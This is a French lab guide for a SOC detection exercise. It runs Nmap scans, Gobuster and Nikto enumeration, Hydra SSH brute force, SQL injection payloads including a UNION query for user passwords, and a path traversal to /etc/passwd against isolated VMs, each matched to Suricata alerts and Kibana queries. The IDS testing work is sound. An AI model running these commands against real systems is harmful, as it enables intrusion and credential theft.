# Scénarios d'attaque depuis Kali Linux

> Attaques **uniquement** contre les VM du laboratoire (réseau isolé). Kali : `192.168.56.106`,
> victime : `192.168.56.30`, ELK : `192.168.56.10`.

Pendant chaque scénario, garder ouverts sur Kali :

```bash
ssh orange@<IP_IDS>   'sudo tail -f /var/log/suricata/fast.log'   # détection
ssh orange@192.168.56.30 'sudo tail -f /var/log/auth.log'          # traces côté victime
# Kibana : http://192.168.56.10:5601  → Discover, Data View filebeat-*
```

## 1. Reconnaissance réseau — Nmap

```bash
sudo nmap -sS -p 1-1000 192.168.56.30          # scan SYN (réalisé)
sudo nmap -sS -sV -p- 192.168.56.30            # tous les ports + versions
sudo nmap -sF 192.168.56.30                    # scan FIN   (SID 1000005)
sudo nmap -sN 192.168.56.30                    # scan NULL  (SID 1000006)
sudo nmap -sX 192.168.56.30                    # scan Xmas  (SID 1000007)
```

- **Résultat observé :** ports 22 et 80 ouverts, 998 ports filtrés (UFW), scan terminé en moins de 6 s.
- **Détection :** `SOC LAB - Possible Port Scan (Nmap SYN)` (SID 1000002, priorité 2).
- **KQL :** `alert.signature_id : 1000002`

## 2. Énumération web — Gobuster / Nikto

```bash
gobuster dir -u http://192.168.56.30 -w /usr/share/wordlists/dirb/common.txt
nikto -h http://192.168.56.30
```

- **Résultat observé :** 4 613 noms testés ; `index.html` (200) ; `.hta`, `.htpasswd`, `.htaccess`,
  `server-status` (403).
- **Détection prévue :** SID 1000004 (user-agent Gobuster), SID 1000305 (Nikto). Aucune alerte capturée à ce jour.
- **KQL :** `alert.signature_id : (1000004 or 1000305)` ou, côté Apache, `http.response.status_code : 403`

## 3. Brute force SSH — Hydra

```bash
hydra -l root   -P passwords.txt -t 4 ssh://192.168.56.30
hydra -l orange -P passwords.txt -t 4 ssh://192.168.56.30
```

`passwords.txt` : petite liste de test (ne jamais utiliser de vrais mots de passe). Exemple :
`head -n 200 /usr/share/wordlists/rockyou.txt > passwords.txt`

- **Résultat observé :** deux essais, aucun mot de passe trouvé (`PermitRootLogin no`, `MaxAuthTries 3`).
- **Détection :** SID 1000003 côté réseau ; côté hôte, échecs dans `auth.log`.
- **KQL :** `alert.signature_id : 1000003` ou `system.auth.ssh.event : "Failed" and source.ip : 192.168.56.106`

## 4. Injection SQL

```bash
# Sur Apache (page inexistante -> 404, aucune exploitation)
curl -i "http://192.168.56.30/page.php?id=1'%20OR%201=1--"

# Sur DVWA (démonstration du 19/11/2026)
curl -s -o /dev/null "http://192.168.56.30:8081/?id=1'%20OR%201=1--"
ping -c 4 192.168.56.30
```

- **Détection :** `SOC LAB - SQL Injection (OR 1=1)` (SID 1000301, priorité 1) à 13:20:51,
  visible dans Kibana à 13:20:55 ; puis `ICMP Echo Request` (SID 1000001, priorité 3) à 13:21:03.
- **KQL :** `event_type : "alert" and alert.signature_id : 1000301`

## 5. Compléments (non encore testés)

```bash
curl -s -o /dev/null "http://192.168.56.30:8081/?id=1%20UNION%20SELECT%20user,password%20FROM%20users"  # SID 1000302
curl -s -o /dev/null --path-as-is "http://192.168.56.30/../../etc/passwd"                               # SID 1000303
```

Script d'enchaînement : [`run_scenarios.sh`](run_scenarios.sh).
